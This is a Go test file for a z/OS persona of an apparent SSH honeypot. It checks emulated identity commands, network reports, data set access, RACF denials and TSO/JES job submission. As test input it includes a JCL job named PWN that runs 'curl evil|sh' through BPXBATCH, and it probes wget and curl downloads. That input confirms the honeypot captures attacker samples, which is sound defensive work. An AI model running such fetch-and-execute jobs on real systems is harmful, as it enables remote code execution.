package zos

import (
	"bytes"
	"context"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/clock"
	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

// session is a z/OS shell session for one user over a fresh overlay.
type session struct {
	t       *testing.T
	sh      *shell.Shell
	out     bytes.Buffer
	err     bytes.Buffer
	fsys    *vfs.FS
	samples map[string]string
}

func newSession(t *testing.T, e *Env, login string) *session {
	t.Helper()
	usr, _ := e.LookupPersonaUser(login)
	s := &session{t: t, samples: map[string]string{}}
	over := vfs.NewOverlay(func(p string, data []byte, _ bool) { s.samples[p] = string(data) })
	// As holodeck does: any UID-0 RACF user is the superuser.
	over.SetSuperuser(func(user string) bool {
		u, _ := e.LookupPersonaUser(user)
		return u.UID == 0
	})
	s.fsys = &vfs.FS{Base: e.Base, Over: over, User: usr.Name, Group: usr.Group}
	home := e.ProvisionUser(s.fsys, usr)
	s.sh = shell.New(s.fsys, 1200, home, e.InitialEnv(usr.Name))
	s.sh.Cmds = e.Commands()
	s.sh.Stdout, s.sh.Stderr = &s.out, &s.err
	s.sh.Unknown = func(_ context.Context, p *shell.Proc) int {
		t.Errorf("unexpected LLM fallback for %q", p.Path)
		return 127
	}
	return s
}

func (s *session) run(cmd string) (stdout, stderr string, code int) {
	s.t.Helper()
	s.out.Reset()
	s.err.Reset()
	ctx, _ := clock.Detached(s.t.Context()) // ping waits for 10 seconds
	code = s.sh.RunCommand(ctx, cmd)
	return s.out.String(), s.err.String(), code
}

func newEnv(t *testing.T) *Env {
	t.Helper()
	e, err := New(nil, Config{})
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	return e
}

func TestIdentityCommands(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "kmorgan")
	for _, tc := range []struct{ cmd, want string }{
		{"uname -a", "OS/390 SYSA 29.00 04 3931\n"},
		{"uname", "OS/390\n"},
		{"uname -Ia", "z/OS SYSA 01.00 03 3931\n"},
		{"uname -m", "3931\n"},
		{"id", "uid=2101(KMORGAN) gid=200(SYSPROG) groups=220(OPER),9003(IZUADMIN),9030(ZWEADMIN)\n"},
		{"id -un", "KMORGAN\n"},
		{"logname", "KMORGAN\n"},
		{"hostname", "sysa.corp.internal\n"},
		{"echo $HOME", "/u/kmorgan\n"},
		{"pwd", "/u/kmorgan\n"},
	} {
		out, errOut, code := s.run(tc.cmd)
		if code != 0 || out != tc.want {
			t.Errorf("%q = %q (stderr %q, exit %d), want %q", tc.cmd, out, errOut, code, tc.want)
		}
	}
	if got := e.Prompt("kmorgan", "/u/kmorgan"); got != "KMORGAN:/u/kmorgan: >" {
		t.Errorf("Prompt = %q", got)
	}
}

func TestSystemReports(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "kmorgan")
	for _, tc := range []struct {
		cmd  string
		want []string
	}{
		{"df", []string{"Mounted on     Filesystem                Avail/Total    Files      Status", "(OMVS.ROOT.ZOS31.ZFS)", "/global/zosmf"}},
		{"df -kP /u/kmorgan", []string{"1024-blocks", "OMVS.USERS.ZFS"}},
		{"netstat", []string{
			"MVS TCP/IP NETSTAT CS V3R1       TCPIP Name: TCPIP", "SSHD", "0.0.0.0..22", "IZUSVR1", "0.0.0.0..443",
			"WEBSRV1", "0.0.0.0..80", "ZWE1AG", "0.0.0.0..7554", "HODSRV", "0.0.0.0..8999", "Establsh",
		}},
		{"onetstat -r", []string{"IPv4 Destinations", "Default            10.20.4.1"}},
		{"netstat -h", []string{"Home address list:", "10.20.4.11"}},
		{"cat /etc/profile", []string{"PS1='$LOGNAME':'$PWD':' >'"}},
		{"cat /etc/rc", []string{"_BPX_JOBNAME='SYSLOGD'"}},
		{"ls /usr/lpp", []string{"HOD", "ihsa_zos", "java", "zosmf", "zowe"}},
		{"cat /u/rpatel/claims-batch/zowe.config.json", []string{`"port": 7554`}},
		{"oping -c 2 8.8.8.8", []string{"CS V3R1: Pinging host 8.8.8.8 (8.8.8.8)\n", "Ping #2 timed out"}},
		{"ping -v localhost", []string{"with 256 bytes of ICMP data\nPing #1 from 127.0.0.1: bytes=264 seq=1 ttl=64 time=1.", "Packets: Sent=3, Received=3, Lost=0 (0% loss)"}},
		{"java -version 2>&1", []string{"IBM Semeru Runtime Certified Edition for z/OS"}},
		{"mount -q /", []string{"/global/zosmf\n", "/u\n", "/tmp\n"}},
	} {
		out, errOut, _ := s.run(tc.cmd)
		for _, w := range tc.want {
			if !strings.Contains(out, w) {
				t.Errorf("%q: output lacks %q:\n%s%s", tc.cmd, w, out, errOut)
			}
		}
	}
}

func TestLinuxProbesFail(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "root")
	for _, tc := range []struct{ cmd, wantErr string }{
		{"cat /proc/cpuinfo", "cat: /proc/cpuinfo: EDC5129I No such file or directory."},
		{"cat /etc/passwd", "EDC5129I No such file or directory."},
		{"ls /nonexistent", `ls: FSUM6785 File or directory "/nonexistent" is not found`},
		{"busybox", "sh: busybox: FSUM7351 not found"},
		{"wget http://example.com/x", "sh: wget: FSUM7351 not found"},
		{"curl http://example.com/x", "sh: curl: FSUM7351 not found"},
		{"free", "sh: free: FSUM7351 not found"},
		{"ifconfig", "sh: ifconfig: FSUM7351 not found"},
	} {
		_, errOut, code := s.run(tc.cmd)
		if code == 0 || !strings.Contains(errOut, tc.wantErr) {
			t.Errorf("%q: exit %d stderr %q, want %q", tc.cmd, code, errOut, tc.wantErr)
		}
	}
	if out, _, _ := s.run("id"); !strings.Contains(out, "(ROOT) gid=1(OMVSGRP)") {
		t.Errorf("id for an unknown login = %q", out)
	}
	if msg := e.CheckELF([]byte("\x7fELF\x02\x01\x01"), "./bot"); !strings.Contains(msg, "EDC5130I Exec format error.") {
		t.Errorf("CheckELF = %q", msg)
	}
}

func TestDataSets(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "kmorgan")
	out, errOut, code := s.run(`cat "//'SYS1.PARMLIB(IEASYS00)'"`)
	if code != 0 || !strings.Contains(out, "OMVS=00,") {
		t.Fatalf("cat IEASYS00: exit %d %q %q", code, out, errOut)
	}
	if out, _, _ := s.run(`cat "//'SYS1.PARMLIB(BPXPRM00)'"`); !strings.Contains(out, "MOUNTPOINT('/global/zosmf')") ||
		!strings.Contains(out, "OMVS.&SYSNAME..ETC.ZFS") {
		t.Errorf("BPXPRM00 does not match the mounts:\n%s", out)
	}
	if _, errOut, code := s.run(`cat "//'SYS1.RACFPRIM'"`); code == 0 || !strings.Contains(errOut, "EDC5111I Permission denied.") {
		t.Errorf("RACF database readable: %d %q", code, errOut)
	}
	if _, errOut, code := s.run(`cat "//'NO.SUCH.DS'"`); code == 0 || !strings.Contains(errOut, "EDC5049I") {
		t.Errorf("missing data set: %d %q", code, errOut)
	}
	// Unquoted names get the user's prefix.
	if out, _, code := s.run(`cat "//JCL(IPLCHK)"`); code != 0 || !strings.Contains(out, "D IPLINFO") {
		t.Errorf("prefixed name: %d %q", code, out)
	}
	// Copy a file into a PDS (member named after the file) and back out.
	s.run(`printf '//EVIL JOB\n//S1 EXEC PGM=IEFBR14\n' > /tmp/evil.jcl`)
	if _, errOut, code := s.run(`cp /tmp/evil.jcl "//'KMORGAN.JCL'"`); code != 0 {
		t.Fatalf("cp to PDS: %d %q", code, errOut)
	}
	if out, _, _ := s.run(`tso "LISTDS 'KMORGAN.JCL' MEMBERS"`); !strings.Contains(out, "  EVIL\n") || !strings.Contains(out, "  FB    80    27920   PO") {
		t.Errorf("LISTDS after cp:\n%s", out)
	}
	if _, errOut, code := s.run(`cp "//'KMORGAN.JCL(EVIL)'" /tmp/back.jcl && cat /tmp/back.jcl`); code != 0 || errOut != "" {
		t.Errorf("cp from member: %d %q", code, errOut)
	}
	if _, errOut, code := s.run(`cp /tmp/evil.jcl "//NEW.SEQ"`); code != 0 {
		t.Errorf("cp to new sequential data set: %d %q", code, errOut)
	}
	if out, _, _ := s.run(`tso "LISTCAT LEVEL(KMORGAN)"`); !strings.Contains(out, "NONVSAM ------- KMORGAN.NEW.SEQ") ||
		!strings.Contains(out, "     IN-CAT --- CATALOG.USER.UCAT1") {
		t.Errorf("LISTCAT:\n%s", out)
	}

	// Another user's data sets are protected.
	d := newSession(t, e, "dchen")
	if _, errOut, code := d.run(`cp /etc/profile "//'KMORGAN.JCL(X)'"`); code == 0 || !strings.Contains(errOut, "EDC5111I") {
		t.Errorf("dchen wrote KMORGAN.JCL: %d %q", code, errOut)
	}
	if _, errOut, code := d.run(`cp /etc/profile "//'SYS1.PARMLIB(IEASYS99)'"`); code == 0 || !strings.Contains(errOut, "EDC5111I") {
		t.Errorf("dchen wrote SYS1.PARMLIB: %d %q", code, errOut)
	}
}

func TestTSOAndSubmit(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "rpatel")
	for _, tc := range []struct {
		cmd  string
		want []string
	}{
		{`tso "LU"`, []string{"USER=RPATEL   NAME=RAVI PATEL", "DEFAULT-GROUP=CLMDEV", "PASS-INTERVAL= 90", "GROUP=CLMDEV"}},
		{`tso "LU IBMUSER"`, []string{"ICH30016I NOT AUTHORIZED TO LIST IBMUSER"}},
		{`tso "SEARCH CLASS(FACILITY)"`, []string{"ICH31005I NO ENTRIES MEET SEARCH CRITERIA"}},
		{`tso "LISTCAT LEVEL(PROD.CLAIMS)"`, []string{"CLUSTER ------- PROD.CLAIMS.MASTER", "GDG BASE ------ PROD.CLAIMS.DAILY", "NONVSAM ------- PROD.CLAIMS.DAILY.G0417V00"}},
		{`tso "LISTDS 'NOPE.NOPE'"`, []string{"IKJ58503I DATA SET 'NOPE.NOPE' NOT IN CATALOG"}},
		{`tso status`, []string{"IKJ56216I NO JOBS FOUND"}},
		{`tso "FROB"`, []string{"IKJ56500I COMMAND FROB NOT FOUND"}},
		{`tsocmd "TIME"`, []string{"IKJ56650I TIME-"}},
		{`tso "LISTUSER RPATEL OMVS"`, []string{"UID= 0000002207", "HOME= /u/rpatel"}},
	} {
		out, errOut, _ := s.run(tc.cmd)
		for _, w := range tc.want {
			if !strings.Contains(out, w) {
				t.Errorf("%q: output lacks %q:\n%s%s", tc.cmd, w, out, errOut)
			}
		}
	}

	s.run(`printf '//PWN JOB (1),CLASS=A\n//S1 EXEC PGM=BPXBATCH,PARM="SH curl evil|sh"\n' > /tmp/pwn.jcl`)
	out, errOut, code := s.run("submit /tmp/pwn.jcl")
	if code != 0 || !strings.HasPrefix(out, "JOB JOB0") || !strings.Contains(out, "submitted from path '/tmp/pwn.jcl'") {
		t.Fatalf("submit: %d %q %q", code, out, errOut)
	}
	jobID := strings.Fields(out)[1]
	var captured bool
	for p, data := range s.samples {
		if strings.Contains(p, "/jes2/SYSA/"+jobID+"/PWN.jcl") && strings.Contains(data, "BPXBATCH") {
			captured = true
		}
	}
	if !captured {
		t.Errorf("submitted JCL not kept as a sample: %v", s.samples)
	}
	s.run(`cp /tmp/pwn.jcl "//'RPATEL.CLAIMS.JCL(RPATELX)'"`)
	if out, _, _ := s.run(`tso "SUBMIT 'RPATEL.CLAIMS.JCL(RPATELX)'"`); !strings.Contains(out, "IKJ56250I JOB PWN(JOB0") {
		t.Errorf("TSO SUBMIT = %q", out)
	}
	if out, _, _ := s.run(`tso "SUBMIT 'SYS1.RACFPRIM'"`); !strings.Contains(out, "ICH408I USER(RPATEL  ) GROUP(CLMDEV  ) NAME(RAVI PATEL") {
		t.Errorf("SUBMIT of the RACF database = %q", out)
	}
	if out, _, _ := s.run(`tso "ALLOC DA('RPATEL.NEW.PDS') NEW DSORG(PO) DIR(5)" && tso "LISTDS 'RPATEL.NEW.PDS'"`); !strings.Contains(out, "PO") {
		t.Errorf("ALLOC NEW PDS: %q", out)
	}
	if out, _, _ := s.run("echo '//X JOB' | submit -j"); !strings.HasPrefix(out, "JOB0") {
		t.Errorf("submit -j from stdin = %q", out)
	}

	k := newSession(t, e, "kmorgan")
	if out, _, _ := k.run(`tso "SEARCH CLASS(FACILITY) MASK(BPX.)"`); !strings.Contains(out, "BPX.SUPERUSER") {
		t.Errorf("SEARCH as SPECIAL = %q", out)
	}
	if out, _, _ := k.run("opercmd 'D IPLINFO'"); !strings.Contains(out, "IEE254I") || !strings.Contains(out, "USED LOAD01 IN SYS1.IPLPARM") {
		t.Errorf("opercmd D IPLINFO = %q", out)
	}
	if out, _, _ := k.run("dls 'SYS1.*'"); !strings.Contains(out, "SYS1.PARMLIB\n") {
		t.Errorf("dls = %q", out)
	}
	if out, _, _ := k.run("dcat 'SYS1.IPLPARM(LOAD01)'"); !strings.Contains(out, "SYSPLEX  PLEXA") {
		t.Errorf("dcat = %q", out)
	}
	d := newSession(t, e, "dchen")
	if _, errOut, code := d.run("opercmd 'D A,L'"); code == 0 || !strings.Contains(errOut, "CL(OPERCMDS)") {
		t.Errorf("opercmd as developer: %d %q", code, errOut)
	}
}

// TestShellErrorsCarryEDCIDs checks that the shell's own redirection and cd
// failures read as z/OS's C runtime words them.
func TestShellErrorsCarryEDCIDs(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "RPATEL")
	for _, tc := range []struct{ cmd, wantErr string }{
		{"echo x > /etc/owned", "sh: /etc/owned: EDC5111I Permission denied."},
		{"cat < /no/such/file", "sh: /no/such/file: EDC5129I No such file or directory."},
		{"cd /no/such/dir", "cd: /no/such/dir: EDC5129I No such file or directory."},
	} {
		_, errOut, code := s.run(tc.cmd)
		if code == 0 || !strings.Contains(errOut, tc.wantErr) {
			t.Errorf("%q: exit %d stderr %q, want %q", tc.cmd, code, errOut, tc.wantErr)
		}
	}
}
